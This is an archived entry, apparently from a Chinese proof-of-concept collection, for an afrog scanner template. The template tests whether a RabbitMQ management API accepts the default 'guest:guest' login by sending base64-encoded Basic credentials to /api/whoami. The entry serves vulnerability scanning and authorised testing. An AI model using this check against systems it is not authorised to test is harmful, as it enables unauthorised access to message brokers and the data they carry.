---
title: 'rabbitmq-default-password: RabbitMQ Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: RabbitMQ Default Password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rabbitmq-default-password.yaml
biupoc_url: https://poc.biu.life/ti/q4IRktbgep5UiKs5kN5rzXgPwWyuxZMXkiP-iu_fhqkXWPkrovgNadP2BUnEdmeOz0Rge4ZWTkMzhDTphFZZ
references:
- https://www.rabbitmq.com/docs/passwords
- https://rabbitgui.com/blog/rabbitmq-default-login
- https://www.rabbitmq.com/docs/access-control
- https://stackoverflow.com/questions/72304196/how-to-change-rabbitmq-default-password
- https://github.com/rabbitmq/default-user-credential-updater
- https://serverfault.com/questions/980197/set-rabbitmq-default-guest-password-to-something-else
- https://low-orbit.net/changing-the-rabbitmq-default-password
- https://medium.com/@2bhere4u/how-to-reset-the-rabbitmq-admin-password-inside-a-docker-container-8098a6bc1833
- https://stackoverflow.com/questions/45660189/password-of-rabbitmq-system-user
- https://onlinehelp.ncrvoyix.com/Retail/Solutions/AdvancedStore/Release_6.8_R36/HTML/Topics/Support-Maint/2-SupportTools/11-RabbitMQ/2-RMQPasswords/1-ChangeRMQPassword.htm
---

# rabbitmq-default-password: RabbitMQ Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/q4IRktbgep5UiKs5kN5rzXgPwWyuxZMXkiP-iu_fhqkXWPkrovgNadP2BUnEdmeOz0Rge4ZWTkMzhDTphFZZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：RabbitMQ Default Password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="RabbitMQ-Management"

## PoC

```yaml
id: rabbitmq-default-password

info:
  name: RabbitMQ Default Password
  author: mumu0215
  severity: high
  verified: true
  description: |-
    app="RabbitMQ-Management"
  tags: rabbitmq,defaultpassword
  created: 2023/10/30

rules:
  r0:
    request:
      method: GET
      path: /api/whoami
    expression: response.status == 401
  r1:
    request:
      method: GET
      path: /api/whoami
      headers:
        Authorization: Basic Z3Vlc3Q6Z3Vlc3Q=
    expression: response.status == 200 && response.body.bcontains(b"\"name\":\"guest\"")
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_rabbitmq-default-password-rabbitmq-default-password.yaml`](../../pocs/2025/2025_rabbitmq-default-password-rabbitmq-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/rabbitmq-default-password.yaml
- https://www.rabbitmq.com/docs/passwords
- https://rabbitgui.com/blog/rabbitmq-default-login
- https://www.rabbitmq.com/docs/access-control
- https://stackoverflow.com/questions/72304196/how-to-change-rabbitmq-default-password
- https://github.com/rabbitmq/default-user-credential-updater
- https://serverfault.com/questions/980197/set-rabbitmq-default-guest-password-to-something-else
- https://low-orbit.net/changing-the-rabbitmq-default-password
- https://medium.com/@2bhere4u/how-to-reset-the-rabbitmq-admin-password-inside-a-docker-container-8098a6bc1833
- https://stackoverflow.com/questions/45660189/password-of-rabbitmq-system-user
- https://onlinehelp.ncrvoyix.com/Retail/Solutions/AdvancedStore/Release_6.8_R36/HTML/Topics/Support-Maint/2-SupportTools/11-RabbitMQ/2-RMQPasswords/1-ChangeRMQPassword.htm
